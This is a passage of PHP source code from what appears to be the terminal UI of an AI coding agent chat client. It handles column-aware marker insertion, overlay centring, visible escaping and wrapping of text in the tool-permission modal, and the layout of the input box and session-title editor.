                }
                if ($start < $end) {
                    $keep[] = [$markers[$open][0], $start];
                    $keep[] = [$marker, $end];
                }
                $open = null;
            }
            // Right to left, so each insert leaves the columns still to come
            // where they were; equal columns keep their original order because
            // an insert lands at the EARLIEST byte that reaches its column.
            foreach (array_reverse($keep) as [$marker, $col]) {
                $rows[$row] = self::insertAtColumn($rows[$row], $col, $marker);
            }
        }

        return implode("\n", $rows);
    }

    /**
     * $row with $marker inserted at the earliest byte where the visible width
     * before it is $col. SGR/OSC escapes and zone sentinels already in the
     * row are zero-width here, so the insert never splits an escape or a
     * grapheme cluster. Past the end of the row it is appended.
     */
    private static function insertAtColumn(string $row, int $col, string $marker): string
    {
        if ($col <= 0) {
            return $marker . $row;
        }
        $tokens = preg_split(
            '/(\x1b\[[0-?]*[ -\/]*[@-~]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\\\)|\xEE\x80\x80\/?[A-Za-z0-9._:-]*\xEE\x80\x81|\X)/u',
            $row,
            -1,
            PREG_SPLIT_DELIM_CAPTURE | PREG_SPLIT_NO_EMPTY,
        );
        if ($tokens === false) {
            return $row . $marker;
        }

        $out = '';
        $width = 0;
        foreach ($tokens as $i => $token) {
            if ($token[0] !== "\x1b" && preg_match(self::ZONE_MARKER_PATTERN, $token) !== 1) {
                $width += Width::of($token);
            }
            $out .= $token;
            if ($width >= $col) {
                return $out . $marker . implode('', \array_slice($tokens, $i + 1));
            }
        }

        return $out . $marker;
    }

    /**
     * Columns to shift a centred overlay LEFT so its right edge cannot land
     * past column `$cols`. Never positive: an overlay that already fits stays
     * exactly where {@see Veil::composite()} centred it.
     *
     * Veil centres against the VISIBLE width of the backdrop - since the
     * MarkedFrame compositing rewrite (sugar-overlay ba716c5c3) zone
     * sentinels and their ids cost zero cells there - and this helper must
     * centre against the very same number or its answer describes a placement
     * Veil will never make. At this point the frame still carries the zone
     * sentinels {@see scanRoot()} only strips later; measuring them as cells
     * here would shift the overlay by half their length (and made an
     * over-narrow backdrop chop the overlay's head once the compositor
     * stopped agreeing). An over-wide row is exactly the absolute-cursorTo
     * row collision {@see render()}'s tail clip exists to prevent (the diff
     * renderer paints one logical line per physical row), so the centre is
     * clamped rather than trusted.
     */
    private static function overlayLeftShift(string $backdrop, string $overlay, int $cols): int
    {
        $backdropWidth = 0;
        foreach (explode("\n", $backdrop) as $line) {
            $backdropWidth = max($backdropWidth, self::overlayVisibleWidth($line));
        }

        $overlayWidth = 0;
        foreach (explode("\n", $overlay) as $line) {
            $overlayWidth = max($overlayWidth, self::overlayVisibleWidth($line));
        }

        $centred = Position::CENTER->xOffset($overlayWidth, $backdropWidth);

        return min(0, max(0, $cols - $overlayWidth) - $centred);
    }

    /**
     * Make free text visible, hard-wrap it by cells and clip it for the
     * permission modal.
     *
     * Visible, not sanitized-by-removal ({@see renderPermissionPrompt()} has
     * the why): CRLF and lone CR become row breaks so both halves of a
     * CR-overwrite show on their own rows, every other control is rendered
     * as text by {@see permissionVisible()}, and invalid UTF-8 becomes
     * U+FFFD. Escape sequences thereby read as inert `^[[31m`.
     *
     * Wrapping happens here rather than being left to `Style::width()`
     * because that pads short lines to the modal width but does not break
     * long ones, and a single over-wide row inside a bordered box breaks the
     * border and (per the fixed-viewport clipping in {@see render()}) the
     * row accounting around it. {@see Width::wrap()} counts terminal CELLS
     * per grapheme cluster and hard-breaks an unbroken token - a long path or
     * a base64 blob in a tool argument - between clusters. It replaced
     * `wordwrap()`, which counts BYTES and with its cut flag split UTF-8
     * sequences: 80 CJK characters at 40 columns came back as invalid UTF-8
     * in rows of 4, 26 and 24 cells (audit 15b-19).
     *
     * `$cols` is floored at 2 because a wide (2-cell) cluster cannot fit one
     * column at all, and {@see Width::wrap()}'s hard-break loop never
     * advances on a cluster wider than its budget. Callers pass far more.
     */
    private static function wrapPermissionText(string $text, int $cols): string
    {
        $clean = trim(self::permissionVisible(str_replace(["\r\n", "\r"], "\n", $text)));
        if ($clean === '') {
            return '';
        }

        $rows = explode("\n", Width::wrap($clean, max(2, $cols)));

        if (count($rows) > self::PERMISSION_PROMPT_MAX_ROWS) {
            $hidden = count($rows) - self::PERMISSION_PROMPT_MAX_ROWS;
            $rows = array_slice($rows, 0, self::PERMISSION_PROMPT_MAX_ROWS);
            $rows[] = Lang::t('tui.tool.more_lines', ['count' => $hidden]);
        }

        return implode("\n", $rows);
    }

    /**
     * The modal's "every byte is visible" transform for text that keeps its
     * line breaks: {@see Sanitize::visibleControls()} (UTF-8 repair, C0/DEL
     * as caret notation, C1 as `<U+00XX>`), TAB expanded to
     * {@see Width::TAB_WIDTH} spaces, and the zone sentinels spelled out.
     *
     * TAB is expanded rather than shown as `^I` because it is ordinary layout
     * in a quoted script, and a raw TAB would jump to the terminal's next tab
     * stop - a column the wrap cannot know - so a row could overrun the box.
     *
     * The zone sentinels (U+E000/U+E001) are Private-Use TEXT to sugar-core,
     * so {@see Sanitize::visibleControls()} keeps them; raw, they would forge
     * sugar-mouse zone markup inside the modal. Every other row in the frame
     * strips them ({@see untrusted()}), but this one spells them as
     * `<U+E000>`/`<U+E001>`, the same codepoint form as C1: stripping an
     * invisible character still splices the text either side of it, so the
     * row would show `/tmp` for an argument that is really `/<U+E000>tmp`,
     * and a gate must not show anything other than what will run.
     */
    private static function permissionVisible(string $text): string
    {
        return str_replace(
            ["\t", Sanitize::ZONE_SENTINEL_OPEN, Sanitize::ZONE_SENTINEL_CLOSE],
            [str_repeat(' ', Width::TAB_WIDTH), '<U+E000>', '<U+E001>'],
            Sanitize::visibleControls($text),
        );
    }

    /**
     * {@see permissionVisible()} folded to ONE row for values embedded in a
     * single line (the title, the confirm question): TAB, LF and CR are shown
     * as `^I`, `^J` and `^M` like every other control
     * ({@see Sanitize::visibleControls()} with layout off). Shown rather than
     * folded to a space because a tool name has no business carrying any of
     * them, and a gate should make that visible rather than tidy it away.
     */
    private static function permissionVisibleOneLine(string $text): string
    {
        return str_replace(
            [Sanitize::ZONE_SENTINEL_OPEN, Sanitize::ZONE_SENTINEL_CLOSE],
            ['<U+E000>', '<U+E001>'],
            Sanitize::visibleControls($text, false),
        );
    }

    /**
     * The modal's title: the tool name through {@see permissionVisibleOneLine()},
     * cut to `$room` cells with a trailing `…` when it does not fit, so the
     * title can neither break into a second row nor overrun the box, and a
     * cut name still says that it was cut.
     */
    private static function permissionTitle(string $name, int $room): string
    {
        $visible = self::permissionVisibleOneLine($name);
        $room = max(1, $room);
        if (Width::of($visible) <= $room) {
            return $visible;
        }

        return Width::truncate($visible, $room - 1) . '…';
    }

    /**
     * Floor a CODEPOINT offset onto the grapheme-cluster boundary at or
     * before it (E5) - the one rule both caret splices share: the draft's
     * in {@see renderInput()} and the palette query's in
     * {@see renderPalette()}.
     *
     * `mb_substr()` splits codepoints, so a splice at an un-snapped offset can
     * land between a base character and its combining mark and hand the mark
     * to whatever glyph was spliced in. Snapping DOWN keeps every mark glued
     * to its base and moves the caret back to where a reader would say it
     * sits; snapping UP would silently eat the rest of the cluster behind the
     * caret. The two ends are exact boundaries, so the common offsets - 0 and
     * the whole string - short-circuit without a walk; a mid-text caret costs
     * one ICU walk as far as the caret, the segmentation sugar-core's `Width`
     * already charges for per row (E68 made `ext-intl` the guarantee).
     */
    private static function snapToClusterStart(string $text, int $codepointOffset): int
    {
        return Clusters::boundaryAtOrBefore($text, $codepointOffset);
    }

    /**
     * Paint the input box.
     *
     * The box is painted HERE and not by `TextArea::view()`, deliberately:
     * this styling (theme border, the "> " prompt, the block cursor) is tuned
     * against the status-bar layout below it and the frame clip in
     * {@see render()}, and a second render path would fight it. The widget is read for STATE only — its value and its cursor.
     *
     * The cursor is drawn where the widget says it is, which is what makes
     * cursor motion visible at all; before {@see Chat::$input} existed the
     * glyph was unconditionally appended to the end of the draft. When the
     * cursor IS at the end, this produces byte-identical output to that
     * older form. The offset is snapped to a grapheme-cluster boundary
     * first (E5): the widget walks CODEPOINTS — measured, two Lefts from the
     * end of "e" + U+0301 + "x" answer offset 1, between a base and its
     * combining mark — and splicing a glyph there let the mark compose onto
     * the CURSOR instead of onto its base. At every boundary offset (which
     * is every state the keys themselves can produce) the snap answers
     * unchanged.
     */
    private static function renderInput(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        // The cursor is drawn in EVERY state, in-flight included, and that is the
        // second half of a user-reported bug rather than a cosmetic change. This
        // line read `$chat->inFlight ? '' : '█'`, which was honest while
        // {@see Chat::update()} swallowed every keystroke for the length of a
        // turn — a box that cannot be typed into should not claim a caret. Typing
        // mid-turn now works ({@see Chat::enqueuePrompt()} queues what is sent),
        // so hiding the caret would leave the box looking dead while it is live,
        // and the report would stand with the block fixed.
        $cursor = '█';
        // The in-progress input buffer is untrusted keystroke data (e.g. a
        // bracketed-paste dump can smuggle ESC/C0/DEL). Strip it before it hits
        // the terminal so a paste can't inject control sequences at draw time.
        //
        // Sanitized WHOLE and then split, rather than split and sanitized in
        // halves: `Sanitize::untrusted()` is context-sensitive (it strips ANSI
        // sequences, and its lone-C1 test looks BACKWARD at preceding bytes),
        // so sanitizing two halves can emit bytes sanitizing the whole would
        // drop. This way the painted text is exactly what it always was for
        // every draft, and only the cursor's COLUMN is computed from a second
        // pass over the prefix. Residual, stated because it is real and
        // unfixable without a byte map out of the sanitizer: on a draft whose
        // cursor sits inside an escape sequence (reachable only via a revived
        // checkpoint row, never by typing), the two passes can disagree and
        // the glyph lands a column or two off. Nothing unsafe reaches the
        // terminal either way — both passes strip C0/C1.
        $clean = self::untrusted($chat->inputBuf);
        $at = self::snapToClusterStart(
            $clean,
            min(
                mb_strlen($clean, 'UTF-8'),
                mb_strlen(self::untrusted(
                    mb_substr($chat->inputBuf, 0, $chat->inputCursorOffset(), 'UTF-8')
                ), 'UTF-8'),
            ),
        );
        $draft = mb_substr($clean, 0, $at, 'UTF-8')
            . $cursor
            . mb_substr($clean, $at, null, 'UTF-8');

        // E455, a user-reported bug: this used to be `"> " . $draft` handed
        // straight to the Style below with no width and no wrap, and
        // `Style::render()` does not word-wrap - `Style::width()` only SIZES a
        // box. So an ordinary long sentence painted one row wider than the
        // terminal and ran off the right edge. Every other producer in this
        // file is held to the pane: the transcript goes through
        // {@see fitToPane()} and even {@see renderPermissionPrompt()}
        // hand-rolls its own wrap. The input box was the one pane that skipped
        // the choke point.
        //
        // {@see wrapToPane()}, not `wordwrap()` and not a bare
        // `Width::wrapAnsi()`: a draft can hold wide/CJK cells, which
        // `wordwrap()` counts in BYTES, and wrapToPane() carries the retry +
        // {@see hardFit()} backstop for the grapheme clusters whose wrap and
        // whose measure disagree. The block cursor is spliced in ABOVE, before
        // the wrap, precisely so it is wrapped as the real cell it occupies
        // rather than being appended to a row that is already full - and it is
        // a single cluster, so no break can split it.
        //
        // Only the WIDTH used to be handled here. The height claim in the
        // old comment below — a taller box "costs history rows and stays
        // visible on its own" — held exactly as long as drafts stayed short,
        // and ISS-051 is the report of what happens when one does not: a
        // 300-line draft (or a pasted one) turned the compose area into a
        // wall that scrolled the whole transcript away. The box is now capped
        // at a third of the frame and windowed around the caret, below.
        $inner = max(1, $chat->cols() - self::INPUT_CHROME_COLS);
        // The prompt costs its 2 cells on row 1 only, but the continuation
        // rows pay the same indent so the draft occupies ONE text column all
        // the way down - a wrapped word that jumped left by two cells reads as
        // a second, separate line of input. Below a pane that cannot afford
        // the indent at all the prompt is dropped rather than shrunk: at
        // $inner == 2 the prompt alone is the whole row and the draft would
        // wrap at width 0.
        $indented = $inner > self::INPUT_PROMPT_COLS;
        $textWidth = $indented ? $inner - self::INPUT_PROMPT_COLS : $inner;

        // An empty box shows the grayed guess at the next message after the
        // cursor (→ accepts it, {@see Chat::promptSuggestion()}). Held to ONE
        // row: it is a hint, and a hint that grew the box would shove the
        // transcript up on every turn. The accept hint is the first thing
        // dropped when room runs out, then the suggestion is cut.
        $suggestion = $chat->inputBuf === '' ? $chat->promptSuggestion() : null;
        // Roadmap P-D2: with an Agent View open the box is THAT agent's
        // composer (Enter sends to it, not to the main model), and an empty
        // box says so in place of the main chat's guess — which would only
        // tempt a message to the wrong recipient.
        $composer = $frame->agentView();
        if ($composer !== null && $chat->inputBuf === '') {
            // The clip is ellipsised, not a hard slice: since CL-2's pane
            // auto-dock (8013e0f20) the chat pane is a third of the window at
            // 110 cols, and the broadcast ghost "message all N agents…"
            // overruns that text column. A bare Width::truncate() there shed
            // the plural s and the payload's own ellipsis and printed
            // "message all 3 agent" — which reads as a SINGULAR addressee,
            // inverting the one fact the ghost exists to name. clipWithEllipsis
            // is the file's existing shared clip (session tabs); it keeps the
            // cut honest as "message all 3 agen…".
            $ghost = self::clipWithEllipsis(
                self::oneLine(Lang::t('tui.input.message_agent', ['name' => self::untrusted((string) ($composer['composer'] ?? $composer['name']))])),
                max(0, $textWidth - Width::of($cursor)),
            );
            if (trim($ghost) !== '') {
                $draft = $cursor . Style::new()->foreground($theme->systemLabel)->faint()->render($ghost);
            }
            $suggestion = null;
        }
        if ($suggestion !== null) {
            $ghost = self::oneLine($suggestion);
            $room = $textWidth - Width::of($cursor);
            $accept = self::suggestionAcceptHint();
            $hint = Width::of($ghost) + Width::of($accept) <= $room
                || $room - Width::of($accept) >= self::SUGGESTION_MIN_COLS
                ? $accept
                : '';
            $ghost = Width::truncate($ghost, max(0, $room - Width::of($hint)));
            if (trim($ghost) !== '') {
                $draft = $cursor . Style::new()->foreground($theme->systemLabel)->faint()->render($ghost . $hint);
            }
        }

        $rows = [];
        foreach (self::wrapToPane($draft, $textWidth) as $i => $row) {
            $rows[] = ($indented ? ($i === 0 ? '> ' : '  ') : '') . $row;
        }
        $rows = self::windowInputRows($rows, $chat, $clean, $at, $theme, $indented, $textWidth);

        $box = Style::new()
            ->border(ScreenReaderMode::border(Border::normal()))
            ->borderForeground($theme->border)
            ->padding(0, 1)
            ->render(implode("\n", $rows));

        $titleRow = self::renderTitleEditorRow($chat, $theme);

        return $titleRow === '' ? $box : $titleRow . "\n" . $box;
    }

    /** Lang key of the inline title editor's label ({@see renderTitleEditorRow()}). */
    private const TITLE_EDITOR_LABEL = 'tui.title_editor.label';

    /**
     * ISS-051: cap the compose box at roughly a third of the frame — minus
     * the box's two border rows — and window what does not fit around the
     * caret. The window uses the same reservation as the "/" popup's
     * ({@see renderSlashMenu()}): each hidden edge costs one faint marker row
     * and a marker an edge does not need is handed back to the items, so the
     * box never exceeds its budget. The caret row is located by accumulating
     * the widths of the rows the wrap JUST produced, minus their prompt
     * indent, so wide cells and the '> '/'  ' column are the painted frame's
     * own arithmetic, not a parallel implementation that can drift from it.
     *
     * @param list<string> $rows
     * @param string       $clean  the sanitized draft, pre-cursor-splice
     * @param int          $at     codepoint offset of the caret into $clean,
     *                             snapped to a grapheme-cluster boundary
     * @param bool         $indented whether rows 0.. carry the prompt indent
     * @param int          $textWidth the draft column every row was wrapped at
     *
     * @return list<string>
     */
    private static function windowInputRows(
        array $rows,
        Chat $chat,
        string $clean,
        int $at,
        Theme $theme,
        bool $indented,
        int $textWidth,
    ): array {
        $cap = max(1, intdiv($chat->rows() - 4, 3));
        $count = count($rows);
        if ($count <= $cap) {
            return $rows;
        }

        $caretCol = Width::of(mb_substr($clean, 0, $at, 'UTF-8'));
        $caretRow = $count - 1;
        $acc = 0;
        foreach ($rows as $i => $row) {
            $acc += Width::of($indented ? substr($row, self::INPUT_PROMPT_COLS) : $row);
            if ($acc >= $caretCol) {
                $caretRow = $i;
                break;
            }
        }

        $itemCap = max(1, $cap - 2);
        $start = max(0, min($caretRow - intdiv($itemCap, 2), $count - $itemCap));
        $end = $start + $itemCap;
        if ($start === 0) {
            $end = min($count, $end + 1);
        } elseif ($end === $count) {
            $start = max(0, $start - 1);
        }

        $window = array_slice($rows, $start, $end - $start);
        $moreStyle = Style::new()->foreground($theme->systemLabel)->faint();
        if ($start > 0) {
            array_unshift(
                $window,
                ($indented ? '  ' : '') . $moreStyle->render(self::clipAsciiBanner(Lang::t('tui.input.lines_above', ['count' => $start]), $textWidth)),
            );
        }
        if ($end < $count) {
            $window[] = ($indented ? '  ' : '') . $moreStyle->render(self::clipAsciiBanner(Lang::t('tui.input.lines_below', ['count' => $count - $end]), $textWidth));
        }

        return $window;
    }

    /** Lang key of its key hint, the first thing dropped when the row runs out of room. */
    private const TITLE_EDITOR_HINT = 'tui.title_editor.hint';

    /**
     * The inline session-title editor (roadmap P-A4) as ONE row above the
     * input box, or '' when it is closed. One row and never more: like the
     * box below it, a taller row would only cost history lines, and a title is
     * one line by definition. Held to the terminal width — the hint goes
     * first, then the label narrows to the glyph, then the draft is cut.
     */
    private static function renderTitleEditorRow(Chat $chat, Theme $theme): string
    {
        $editor = $chat->titleEditor();
        if ($editor === null) {
            return '';
        }

        $cols = max(1, $chat->cols());
        $label = '✎ ' . Lang::t(self::TITLE_EDITOR_LABEL) . ' ';
        $hint = '  ' . Lang::t(self::TITLE_EDITOR_HINT);
        if (Width::of($label) + Width::of($hint) + 12 > $cols) {
            $hint = '';
        }
        if (Width::of($label) + 8 > $cols) {
            $label = '✎ ';
        }
        $room = max(1, $cols - Width::of($label) - Width::of($hint));
        $field = Width::truncateAnsi($editor->withWidth(max(1, $room - 1))->view(), $room);
        $faint = Style::new()->foreground($theme->systemLabel)->faint();

        return Width::truncateAnsi($faint->render($label) . $field . ($hint === '' ? '' : $faint->render($hint)), $cols);
    }
}
